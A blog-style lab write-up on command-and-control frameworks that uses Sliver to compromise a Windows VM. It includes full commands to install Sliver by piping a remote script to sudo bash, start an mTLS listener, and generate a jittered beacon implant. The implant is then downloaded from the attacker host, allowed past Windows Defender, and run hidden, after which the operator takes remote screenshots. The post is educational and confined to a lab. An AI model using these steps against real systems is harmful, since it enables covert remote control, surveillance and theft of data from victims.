---
title: "C2 in Practice: How Hackers Control Hundreds of Machines at Once (+ Hacking a Windows)"
description: "A hands-on C2 lab: how frameworks like Sliver let attackers control hundreds of compromised machines with beacons, listeners and jitter."
date: 2026-12-29T00:36:16-03:00
slug: "c2-in-practice-lab-with-sliver"
translationKey: "c2-sliver"
image: "01-1-mkt46iv6alkvrtxg9-nxxg.png"
categories:
    - "Security"
tags:
    - "c2"
    - "sliver"
    - "red-team"
    - "pentesting"
    - "hacking"
draft: false
---
After a hacker manages to break into a machine (whether through phishing, vulnerability exploitation, a leaked password, or any other vector), they need a mechanism to keep controlling that compromised machine.

Thinking about large-scale operations, where hundreds or thousands of machines can be compromised, attackers need a way to manage all of them efficiently. That’s where **C2 (Command and Control)** frameworks come in.

## What Is a C2?

C2 (or C&C) is the set of infrastructure and protocol that an attacker uses to communicate with compromised machines after a successful attack. It has three main pieces:

- **Implant (or agent):** the program that runs on the compromised machine. It’s the one that receives commands and sends back the result.
- **Listener:** the service that waits for implants to connect (usually listening on HTTP(S), DNS, or another common protocol, precisely so it doesn’t stand out in network traffic).
- C2 server / operator: the application the attacker uses to manage the implants: send commands, list active sessions, generate new implants, etc. It’s the “control panel” of the attack.

### Frameworks Used in Crime

There are dozens of C2 frameworks, but the criminal market has consolidated around a few names:

- **Cobalt Strike:** the commercial veteran, made by Fortra. It remains the most used in real intrusions, since cracked builds have been circulating for years and attackers know the tool inside out.
- **Sliver:** open source (GPLv3), written in Go and maintained by Bishop Fox. It’s the “free Cobalt Strike”, with support for mTLS, HTTP(S), DNS, and WireGuard, and it’s used by both APTs and ransomware groups.
- **Mythic:** also open source, with a modular architecture where each agent type is a pluggable “container”.
- **Havoc:** also open source, cited among the frameworks most used by APTs.
- **Brute Ratel:** designed to evade EDR and with closed licensing, but its cracked versions dominate the criminal circuit.

For this article I chose Sliver because it’s a very complete open source framework and it’s used in real attacks.

![Sliver framework site](02-1-sym0nmv9oh2ymjovbxbowq.png)\
*Sliver framework site*

### Beacon vs. Interactive Session

Modern C2 frameworks (Sliver, Cobalt Strike, Mythic, among others) usually offer two implant modes:

- **Interactive session:** the implant keeps a practically constant connection to the server. It’s fast for the attacker to operate, but it generates more visible, constant network traffic.
- **Beacon:** the implant “wakes up” from time to time (for example, every 60 seconds, or with random jitter), asks the server “got any command for me?”, executes it if there is one, and goes back to sleep.

Beacon mode is the favorite in real operations because it generates far less traffic, which makes detection by network tools harder. On top of that, it works well in networks with restricted egress, since it’s the implant that initiates the connection (outbound), not the other way around. Finally, it lets the attacker manage a much larger number of machines without having to keep connections open all the time.

### How Attackers Scale This to Hundreds of Machines

Attacks on specific targets usually involve only one or a few compromised machines. But when the goal is to hit a large number of victims, the operation has to be scalable.

![Example botnet diagram](03-0-j-4stexsttutpjd.png)\
*Example botnet diagram*

Thinking about the famous botnets, where hundreds and thousands of machines are controlled remotely, the attacker needs infrastructure that supports that volume and is hard to take down.

The scale problem shows up on two fronts. The first is how to get the implant onto hundreds of machines without needing a human operating each one. The second is how to make all those machines find the C2 server without the server becoming a single point of failure (if it goes down, or gets discovered and blocked, the whole operation dies at once).

A C2 framework solves these two problems through two strategies: how the implant is distributed, and how the C2 infrastructure is built to handle scale and stay hidden.

### Implant Distribution

Since the goal is to reach as many machines as possible, the attacker needs a distribution vector that is efficient and requires little human intervention. Some common examples:

- **Phishing**: emails that lead the victim to click a malicious link or open an attachment. It’s by far the most common vector, because it exploits the person, not the software.
- **Infected documents and files:** Office spreadsheets and documents with malicious macros, PDFs with embedded scripts, or “cracked” software installers that hide the implant alongside the program you expected.
- **Supply chain compromise:** when the attacker compromises a legitimate piece of software or update, distributing the implant to everyone who trusts that vendor.
- **Direct exploitation:** when the attacker already has access to a machine (through a vulnerability, for example) and uses that access to spread the implant laterally to other machines on the same network.

![Screenshot from the C2 lab](04-0-nf3pnu72gx8parho.gif)

In any of these cases, the result is the same: a large number of different machines, all with the same implant installed, all configured to talk to the same (or the same set of) C2 server(s).

### Redundant and Discreet Infrastructure

With hundreds of implants reporting in, the attacker needs infrastructure that doesn’t depend on a single directly exposed server, whether for resilience (if a server goes down or gets blocked, the operation continues) or for evasion (hiding where the “real” server is).

For that, it’s common to use:

- **Redirectors:** intermediary servers (often cheap and disposable) that only forward implant traffic to the real C2 server, without holding any operation logic. If a redirector is discovered and blocked by the defense team, the attacker loses a “front” server, but the main C2 server stays hidden.
- **Domain fronting / using CDNs and trusted clouds:** routing traffic through legitimate services (public clouds, CDNs) so that implant traffic looks like ordinary traffic to a trusted service, making blocking by IP or domain harder.
- **Domain and IP rotation:** periodically changing the addresses the implants use to connect, so that one block doesn’t take down the whole operation at once.
- **C2 profiles (malleable profiles):** configuring implant traffic to mimic legitimate protocols (as if it were a Windows update, or ordinary traffic from some random site), making signature-based detection harder.

The common architecture is this: mass distribution vectors and resilient infrastructure, often hosted on bulletproof hosting (providers that ignore abuse and complaints, letting criminals keep the C2 up without risk of being taken down by legal requests).

![Cat hiding](05-0-nlcnelxoiip7l6dc.gif)\
*Cat hiding*

## In Practice: Setting Up a C2 Server and Attacking a Target

To show in practice how this kind of operation usually works, I built a controlled lab to demonstrate how this kind of framework works.

### Lab Topology

For this lab, I used my Proxmox server to create two virtual machines on the same internal network, *192.168.30.0/24*:

- **100 (windows)**: the “victim” machine, where the implant will run. IP *192.168.30.179*.
- **101 (kali):** the Sliver server and operator. IP *192.168.30.183*.

Unlike real operations, here everything is very simple: both machines on the same network, no redirectors, no antivirus, no firewall, and no evasion layer at all. The goal is to see the raw mechanism, without noise.

![Both VMs in Proxmox: 100 (Windows victim), 101 (Kali, server/operator)](06-1-2g-zdhqtexovdbczfxx2gg.png)\
*Both VMs in Proxmox: 100 (Windows victim), 101 (Kali, server/operator)*

### 1. Installing Sliver on Kali

The official install is a one-liner:

```bash
curl https://sliver.sh/install | sudo bash
```

The script downloads the latest binary, installs *sliver-server* and *sliver-client* in /usr/local/bin, and sets up the service. Then just check the version:

```bash
sliver version
```

And start the server:

```bash
sliver
```

On first boot it generates the server keys and opens the interactive console. From there on, all commands are typed inside the *sliver >* prompt.

![Screenshot from the C2 lab](07-1-hjvlu-cvqigkx8gdpkx-bg.png)

### 2. Configuring the Listener

Since both VMs are on the same network and there’s nothing in between, I used mTLS (Sliver’s most direct transport, where client and server exchange certificates and the channel is encrypted on both ends). It’s less “realistic” than HTTP(S) behind a CDN, but it’s the easiest to see in the lab.

```bash
sliver > mtls - lhost 0.0.0.0 - lport 8888
```

The 0.0.0.0 makes the listener accept connections on any interface of the Kali VM, and port 8888 is Sliver's default for mTLS (in other words, it's exactly the kind of "factory default" configuration that usually shows up in threat intel reports). To check whether it came up:

```bash
sliver > jobs
```

![Job running](08-1-lplieasz9hgjkp7st5h4ig.png)\
*Job running*

### 3. Generating the Implant (Beacon) for Windows

This is where beacon mode comes in. The full command I used:

```bash
sliver > generate beacon --mtls 192.168.30.183:8888 \
  --os windows --arch amd64 \
  --seconds 60 --jitter 40 \
  --skip-symbols \
  --name lab-beacon \
  --save /home/kali/implants/
```

What each flag does:

- beacon (generates an implant that checks in periodically, instead of an interactive session).
- --mtls 192.168.30.183:8888 (points the implant at the listener we started in the previous step, the Kali IP, not localhost, otherwise Windows won't find it).
- --os windows --arch amd64 (compiles for 64-bit Windows).
- --seconds 60 (the beacon "wakes up" every 60 seconds).
- --jitter 40 (adds up to 40% random variation to that interval). That's what breaks the exact "on the minute, every minute" pattern that gives beaconing away.
- --skip-symbols (strips the binary's symbol table, making the executable smaller and a bit less readable for whoever does reverse engineering).
- --name lab-beacon (the name Sliver gives the generated file/implant).
- --save (directory where the binary is saved).

Generation isn’t instant: Sliver compiles the Go and obfuscates the symbols, which takes some time. When it finishes, it prints the path of the generated file. Checking in the shell:

```bash
file /home/kali/implants/lab-beacon.exe
```

![Beacon generated](09-1-n0fn5innzn5smwu49kwfyw.png)\
*Beacon generated*

![Compiled .exe file, PE32+](10-1-z-rqscbj3s1zpjaexphvpg.png)\
*Compiled .exe file, PE32+*

### 4. Deploying on Windows

With the binary generated, the easiest step in the lab: spin up an HTTP server on Kali and download the file on the Windows VM.

On Kali:

```bash
cd /home/kali/implants/
python3 -m http.server 8000
```

![Left: Kali hosting the malware. Right: the freshly installed Windows](11-1-q7q-zmnlhs1zc6ogsd5txq.png)\
*Left: Kali hosting the malware. Right: the freshly installed Windows*

On the Windows VM, via PowerShell:

```powershell
Invoke-WebRequest -Uri http://192.168.30.183:8000/lab-beacon.exe -OutFile C:\Users\lab\lab-beacon.exe
```

![Downloading the implant](12-1-k-niaouxxvcvaxma90hefq.png)\
*Downloading the implant*

### The unexpected happened

Windows Defender detected the malware…

Jokes aside, as basic as Windows Defender is, it managed to detect that there was something suspicious in our executable. Since we created it “raw” with no evasion at all, it’s easy for any EDR to identify it.

![Screenshot from the C2 lab](13-1-u5m2pvozyxnz2kivv22nfa.png)

Anyway, I just told Windows Defender to keep the file. Let’s continue.

![Windows Defender after I said everything was fine](14-0-wpgh9dnqjo-2yz2z.gif)\
*Windows Defender after I said everything was fine*

Then just run it. To avoid leaving a black window open on screen, the implant was executed as a background process (it’s a binary with a GUI subsystem, so the window doesn’t always show up, but in the lab I made it explicit):

```powershell
Start-Process C:\Users\lab\lab-beacon.exe -WindowStyle Hidden
```

And that’s it. Our malware is running.

![lab-beacon.exe running](15-1-oklszrage5bqhu6xtr2jna.png)\
*lab-beacon.exe running*

### 5. Session Open: Operating the Beacon

Back to the Sliver console, now on Kali: the beacon shows up in the list as soon as it checks in for the first time. Since it only talks to the server every ~60s (with jitter), it can take up to a minute and a half for it to appear.

```bash
sliver > beacons
```

![Active beacons, there’s our target](16-1-bbuqpoxmn0vyeq3ksbz9jg.png)\
*Active beacons, there’s our target*

The Next Check-in column shows when it will talk again. Unlike a session, a beacon isn’t a persistent connection: each command you type goes into a queue and is only delivered when the implant wakes up and asks “anything for me?”.

To select the beacon and run commands:

```bash
sliver > use e44c2298
```

Basic commands I tested inside it:

- info (machine information: hostname, user, OS, architecture, processes. It's the implant's "who am I").
- getuid (confirms the user the beacon is running as).
- pwd and ls (current directory and file listing, just like a shell).
- screenshot (takes a screenshot of the screen).

```text
[beacon] sliver > info
[beacon] sliver > getuid
[beacon] sliver > pwd
[beacon] sliver > ls
[beacon] sliver > screenshot
```

![Commands executed.](17-1-mokztpgw18djphqczotgdw.png)\
*Commands executed.*

Notice something: the commands were turned into tasks, because Sliver is waiting for the beacon’s next check-in.

In interactive session mode the return would be immediate. That’s exactly the cost of “low and slow”: you trade speed for discretion, and you trade a persistent connection for spaced-out check-ins. In an operation with hundreds of machines, it’s a price worth paying.

![Tasks finished.](18-1-gmr21s2chql94qv-bemvrg.png)\
*Tasks finished.*

![Screenshot our implant took.](19-1-1tgjai-bynyajxgaqibv3w.png)\
*Screenshot our implant took.*

## Conclusion

With this simple lab, we got to see in practice how a modern C2 framework works, and how it lets an attacker control hundreds of compromised machines efficiently and discreetly.

![Cat](20-0-8q0vqfktz9u75-u2.gif)\
*Cat*

And please. DON’T deploy anything on a machine that isn’t yours.
